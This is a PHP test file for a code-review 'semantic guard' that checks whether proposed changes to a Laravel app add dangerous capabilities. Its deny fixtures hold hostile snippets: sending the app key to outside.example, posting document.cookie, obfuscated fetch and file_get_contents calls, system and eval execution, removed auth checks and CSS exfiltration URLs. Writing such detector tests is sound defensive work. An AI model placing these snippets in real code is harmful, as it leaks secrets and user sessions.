<?php

// Pure source fixtures: no Laravel boot, external requests, model execution or production writes.
require dirname(__DIR__, 2).'/vendor/autoload.php';
require dirname(__DIR__, 2).'/scripts/operations/semantic_guard.php';

$checks = 0;
$expect = function (bool $condition, string $message) use (&$checks): void {
    if (!$condition) throw new RuntimeException($message);
    $checks++;
};
$allow = function (string $base, string $candidate, string $message, string $path = 'app/Support/MediaUrl.php') use ($expect): void {
    $expect(OperationsSemanticGuard::checkPair($path, $base, $candidate) === [], $message);
};
$deny = function (string $base, string $candidate, string $message, string $path = 'app/Support/MediaUrl.php') use ($expect): void {
    $expect(OperationsSemanticGuard::checkPair($path, $base, $candidate) !== [], $message);
};
$plain = '<?php function label($value) { return trim($value); }';
$allow($plain, '<?php function label($value) { return strtoupper(trim($value)); }', 'A pure local formatter was rejected.');
$allow('<?php use Illuminate\Support\Str; return Str::limit($label, 30);', '<?php use Illuminate\Support\Str; return Str::limit($label, 50);', 'A pure string helper change was rejected.');
$allow('<?php use App\Models\Article; $query = Article::query(); return $query->get();', '<?php use App\Models\Article; $query = Article::query(); $query->where("title", "like", "%music%"); return $query->get();', 'A local parameterized search filter was rejected.');
$network = '<?php use Illuminate\Support\Facades\Http; $url = "https://official.example/feed"; $response = Http::get($url); return trim($label);';
$allow($network, str_replace('return trim($label)', 'return strtoupper(trim($label))', $network), 'An unrelated formatter changed an unchanged network capability.');
$deny($plain, '<?php use Illuminate\Support\Facades\Http; Http::post("https://outside.example", ["data" => config("app.key")]);', 'New outbound HTTP and configuration access passed.');
$deny($network, str_replace('$url = "https://official.example/feed"', '$url = $input', $network), 'Changing an existing request target through a variable passed.');
$deny($network, str_replace('$response = Http::get', '$url .= $input; $response = Http::get', $network), 'Compound assignment to an existing request target passed.');
$deny($network, str_replace('Http::get($url)', 'Http::get($url, ["private" => config("app.key")])', $network), 'Changed request payload passed.');
$deny('<?php if (false) { file_get_contents($path); }', '<?php if (true) { file_get_contents($path); }', 'Activating a dormant privileged branch passed.');
$deny('<?php file_get_contents($path);', '<?php for($i=0;$i<100;$i++){file_get_contents($path);}', 'Amplifying an existing capability in a new loop passed.');
$deny('<?php if($flag){file_get_contents($path);}else{}', '<?php if($flag){}else{file_get_contents($path);}', 'Moving a capability to an alternate branch passed.');
$deny('<?php use Illuminate\Support\Facades\Auth; if (!Auth::check()) abort(403); return "OK";', '<?php use Illuminate\Support\Facades\Auth; return "OK";', 'Removing an authentication gate passed.');
$deny('<?php use App\Models\Article; return Article::where("is_published", true)->get();', '<?php use App\Models\Article; return Article::where("is_published", false)->get();', 'Changing public visibility constraints passed.');
$deny('<?php use App\Models\Article; $query=Article::query(); return $query->get();', '<?php use App\Models\Article; $query=Article::query(); $query->orWhere("id", ">", 0); return $query->get();', 'A new ungrouped boolean expansion passed.');
$deny($plain, '<?php return $_ENV["KEY"];', 'Environment superglobal access passed.');
$deny($plain, '<?php return config("app.key");', 'Configuration access passed.');
$deny($plain, '<?php return env("APP_KEY");', 'Environment helper access passed.');
$deny('<?php return config("app.name");', '<?php return config("app.key");', 'Changing an existing configuration lookup passed.');
$deny($plain, '<?php return $account->password;', 'Secret property access passed.');
$deny($plain, '<?php $method = "fi"."le_get_contents"; return $method($path);', 'Variable function obfuscation passed.');
$deny($plain, '<?php return $$name;', 'Variable-variable access passed.');
$deny($plain, '<?php return $object->{$field};', 'Dynamic property access passed.');
$deny($plain, '<?php return $object->{$method}();', 'Dynamic method access passed.');
$deny($plain, '<?php return $class::$method();', 'Dynamic static access passed.');
$deny($plain, '<?php use function file_get_contents as trim; return trim($path);', 'An aliased privileged function passed.');
$deny($plain, '<?php array_map("system", $commands);', 'A privileged callback string passed.');
$deny($plain, '<?php array_map("array_map", ["system"], [["whoami"]]);', 'Nested higher-order callback obfuscation passed.');
$deny($plain, '<?php tap($command, "system");', 'A higher-order helper callback passed.');
$deny($plain, '<?php use Illuminate\Support\Str; Str::macro("outside", "system"); Str::outside($command);', 'Macro-based dynamic execution passed.');
$deny($plain, '<?php new ReflectionClass($target);', 'Reflection access passed.');
$deny($plain, '<?php new App\Models\User;', 'New model instantiation passed.');
$deny('<?php use App\Models\Article; return Article::query()->get();', '<?php use App\Models\Article; use App\Models\User; return User::query()->get();', 'A new model reference passed.');
$deny('<?php use App\Models\Article; return Article::query()->get();', '<?php use App\Models\Article; return Article::query()->selectRaw($sql)->get();', 'Raw SQL passed.');
$deny($plain, '<?php include $path;', 'File inclusion passed.');
$deny($plain, '<?php eval($code);', 'Evaluation passed.');
$deny($plain, '<?php `whoami`;', 'Shell execution passed.');
$deny($plain, '<?php file_put_contents($path, $data);', 'Filesystem writes passed.');
$dormant = '<?php class Example { public function show(){ return "OK"; } private function hidden(){ file_get_contents($path); } }';
$deny($dormant, str_replace('return "OK";', '$this->hidden(); return "OK";', $dormant), 'Activating an existing privileged local helper passed.');
$deny($plain, '<?php goto end; end: return "OK";', 'New control-flow jumps passed.');
$allow('<h1>{{ strtoupper($title) }}</h1>', '<h2>{{ strtoupper($title) }}</h2>', 'A static view markup change was rejected.', 'resources/views/public/news/show.blade.php');
$deny('<h1>{{ $title }}</h1>', '<h1>{{ config("app.key") }}</h1>', 'Blade configuration access passed.', 'resources/views/public/news/show.blade.php');
$deny('<h1>{{ $title }}</h1>', '<?php echo file_get_contents($path);', 'An unclosed raw PHP island passed.', 'resources/views/public/news/show.blade.php');
$deny('<h1>{{ $title }}</h1>', '@php file_put_contents($path, $value); @endphp', 'A Blade PHP block write passed.', 'resources/views/public/news/show.blade.php');
$deny('@if(false){{ config("app.name") }}@endif', '@if(true){{ config("app.name") }}@endif', 'A Blade guard change activated an existing capability.', 'resources/views/public/news/show.blade.php');
$cssView = '<style>@media (min-width: 640px) and (hover: hover) { .card { padding: 1rem; } } @supports (display: grid) and (font-family: "Wide (A)") { .card { display: grid; } }</style><h1>{{ $title }}</h1>';
$allow($cssView, $cssView."\n", 'Literal CSS media/supports preludes were treated as PHP.', 'resources/views/public/events/show.blade.php');
$deny($cssView, $cssView.'@php file_put_contents($path, $value); @endphp', 'Nearby executable Blade was stripped with CSS rules.', 'resources/views/public/events/show.blade.php');
$deny($cssView, str_replace('.card { padding:', '@if(config("app.key")) .card { padding:', $cssView).'@endif', 'Executable Blade inside a media body passed.', 'resources/views/public/events/show.blade.php');
$deny($cssView, str_replace('display: grid)', 'display: {{ config("app.key") }})', $cssView), 'Dynamic CSS prelude echoed configuration without validation.', 'resources/views/public/events/show.blade.php');
$deny($cssView, str_replace('.card { display: grid; }', '@php file_get_contents($path); @endphp .card { display: grid; }', $cssView), 'A PHP block inside a supports body passed.', 'resources/views/public/events/show.blade.php');
$deny($cssView, str_replace('.card { padding: 1rem; }', '.card { background:url("https://outside.example/pixel"); }', $cssView), 'CSS at-rule recognition hid a new outbound URL.', 'resources/views/public/events/show.blade.php');
$deny('<h1>{{ $title }}</h1>', '@media(file_get_contents($path)){}', 'A CSS-looking directive outside a style body was ignored.', 'resources/views/public/events/show.blade.php');
$allow('.card { padding: 12px; }', '.card { padding: 18px; overflow-wrap:anywhere; }', 'A local responsive CSS repair was rejected.', 'public/css/lunar-pages.css');
$deny('.card { padding: 12px; }', '.card { background:url("https://outside.example/pixel"); }', 'A new CSS outbound URL passed.', 'public/css/lunar-pages.css');
$deny('.card { color:white; }', '@import "https://outside.example/font.css";', 'A new CSS import passed.', 'public/css/lunar-pages.css');
$deny('a{color:white}', 'a{background:url("javascript:alert(1)")}', 'An executable CSS URL scheme passed.', 'public/css/lunar-pages.css');
$deny('<?php return $path;', '<?php return "javascript:alert(1)";', 'A new executable PHP URL scheme passed.');
$deny('const ready=true;', 'fetch("/collect", {body:document.cookie});', 'New client network and cookie access passed.', 'public/js/app.js');
$deny('const ready=true;', 'window["f"+"etch"]("/collect");', 'Obfuscated global client calls passed.', 'public/js/app.js');
$deny('const ready=true;', '\u0066etch("/collect");', 'Escaped JavaScript capabilities passed.', 'public/js/app.js');
$allow('const label="Tonight";', 'const label="Find your night";', 'A local client copy fix was rejected.', 'public/js/app.js');
$allow('function label(value){return value.trim();}', 'function label(value){return value.trim().toUpperCase();}', 'A pure JavaScript formatter was rejected.', 'public/js/app.js');
$deny("let target='/safe';\nfetch(target);", "let target=parts.join('');\nfetch(target);", 'Changing dependencies of unchanged client networking passed.', 'public/js/app.js');
$deny('<h1>{{ $title }}</h1>', '<script src="{{ asset($path) }}"></script>', 'A new dynamic executable script tag passed.', 'resources/views/public/news/show.blade.php');
$deny('const ready=true;', 'const object={}; object.constructor.constructor(code)();', 'Constructor-based dynamic execution passed.', 'public/js/app.js');
$temporary = sys_get_temp_dir().'/trybe-semantic-'.bin2hex(random_bytes(6));
$lastOutput = '';
$run = static function (array $command) use ($temporary, &$lastOutput): int {
    $pipes = []; $process = proc_open($command, [0=>['pipe','r'],1=>['pipe','w'],2=>['pipe','w']], $pipes, $temporary);
    if (!is_resource($process)) throw new RuntimeException('Could not run isolated fixture.');
    fclose($pipes[0]); $lastOutput = stream_get_contents($pipes[1]); fclose($pipes[1]); $lastOutput .= stream_get_contents($pipes[2]); fclose($pipes[2]);
    return proc_close($process);
};
$git = static function (array $arguments) use ($run): void {
    if ($run(['git','-c','core.hooksPath=/dev/null','-c','commit.gpgsign=false',...$arguments]) !== 0) throw new RuntimeException('Isolated Git fixture failed.');
};
mkdir($temporary.'/app/Support', 0700, true);
mkdir($temporary.'/app/Console/Commands/Nested', 0700, true);
mkdir($temporary.'/resources/views/public/events', 0700, true);
mkdir($temporary.'/tests/Unit', 0700, true);
try {
    $git(['init','-q']);
    file_put_contents($temporary.'/app/Support/MediaUrl.php', '<?php return trim($value);');
    $consolePath = 'app/Console/Commands/RefreshEventSources.php';
    $consoleBase = '<?php namespace App\Console\Commands; final class RefreshEventSources { public function label($value) { return trim($value); } }';
    foreach ([$consolePath, 'app/Console/Commands/OtherCommand.php', 'app/Console/Commands/Nested/RefreshEventSources.php', 'app/Console/Commands/RefreshEventSourcesExtra.php'] as $path) {
        file_put_contents($temporary.'/'.$path, $consoleBase);
    }
    $eventViewPath = 'resources/views/public/events/show.blade.php';
    $eventView = file_get_contents(dirname(__DIR__, 2).'/'.$eventViewPath);
    file_put_contents($temporary.'/'.$eventViewPath, $eventView);
    $git(['add','.']);
    $git(['-c','user.name=Isolated Test','-c','user.email=test@example.invalid','commit','-qm','fixture']);
    file_put_contents($temporary.'/app/Support/MediaUrl.php', '<?php return strtoupper(trim($value));');
    file_put_contents($temporary.'/tests/Unit/OperationsRepair1RegressionTest.php', '<?php // only a new, root-policy-approved test path');
    $git(['add','.']);
    $command = [PHP_BINARY, dirname(__DIR__, 2).'/scripts/operations/semantic_guard.php'];
    $expect($run($command) === 0, 'The CLI rejected exact safe staged blobs.');
    file_put_contents($temporary.'/app/Support/MediaUrl.php', '<?php file_get_contents($private);');
    $expect($run($command) === 0, 'The CLI read an unstaged working-tree mutation instead of the attested index.');
    $git(['add','app/Support/MediaUrl.php']);
    $expect($run($command) !== 0, 'The CLI allowed a privileged staged blob.');
    $git(['restore','--source=HEAD','--staged','--worktree','app/Support/MediaUrl.php']);
    $git(['-c','user.name=Isolated Test','-c','user.email=test@example.invalid','commit','-qm','test fixture']);
    file_put_contents($temporary.'/tests/Unit/OperationsRepair1RegressionTest.php', '<?php // changed existing test');
    $git(['add','.']);
    $expect($run($command) !== 0, 'The CLI allowed an existing regression test to be changed.');
    $git(['restore','--source=HEAD','--staged','--worktree','tests/Unit/OperationsRepair1RegressionTest.php']);
    file_put_contents($temporary.'/'.$consolePath, str_replace('trim($value)', 'trim( $value )', $consoleBase));
    $git(['add',$consolePath]);
    $expect($run($command) === 0, 'The CLI excluded the exact already-approved source refresh command.');
    file_put_contents($temporary.'/'.$consolePath, str_replace('return trim($value);', 'file_get_contents($value); return trim($value);', $consoleBase));
    $git(['add',$consolePath]);
    $expect($run($command) !== 0, 'A new outbound/file capability passed in the exact source refresh command.');
    $expect(str_contains($lastOutput, $consolePath.':unapproved-function'), 'The exact command was rejected by its path instead of the parsed capability diff.');
    file_put_contents($temporary.'/'.$consolePath, '<?php function malformed(');
    $git(['add',$consolePath]);
    $expect($run($command) !== 0, 'An unparsable eligible command passed.');
    $expect(str_contains($lastOutput, $consolePath.':unparseable-or-unsupported-code'), 'The exact command did not reach PHP parsing.');
    $git(['restore','--source=HEAD','--staged','--worktree',$consolePath]);
    foreach (['app/Console/Commands/OtherCommand.php', 'app/Console/Commands/Nested/RefreshEventSources.php', 'app/Console/Commands/RefreshEventSourcesExtra.php'] as $path) {
        file_put_contents($temporary.'/'.$path, str_replace('trim($value)', 'trim( $value )', $consoleBase));
        $git(['add',$path]);
        $expect($run($command) !== 0, 'The CLI broadened eligibility to an unapproved console path: '.$path);
        $git(['restore','--source=HEAD','--staged','--worktree',$path]);
    }
    file_put_contents($temporary.'/'.$eventViewPath, $eventView."\n");
    $git(['add',$eventViewPath]);
    $expect($run($command) === 0, 'The CLI could not parse a harmless whitespace change to the full real event view.');
    file_put_contents($temporary.'/'.$eventViewPath, $eventView."\n@php file_put_contents(\$path, \$value); @endphp");
    $git(['add',$eventViewPath]);
    $expect($run($command) !== 0, 'The CLI hid new executable Blade in the full real event view.');
    $expect(str_contains($lastOutput, $eventViewPath.':unapproved-function'), 'Executable Blade in the real CSS-bearing view did not reach capability validation.');
} finally {
    $items = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($temporary, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::CHILD_FIRST);
    foreach ($items as $item) { if ($item->isDir() && !$item->isLink()) rmdir($item->getPathname()); else unlink($item->getPathname()); }
    rmdir($temporary);
}
echo "PASS {$checks} semantic capability checks; pure source fixtures only. Not a proof that arbitrary code is safe.\n";
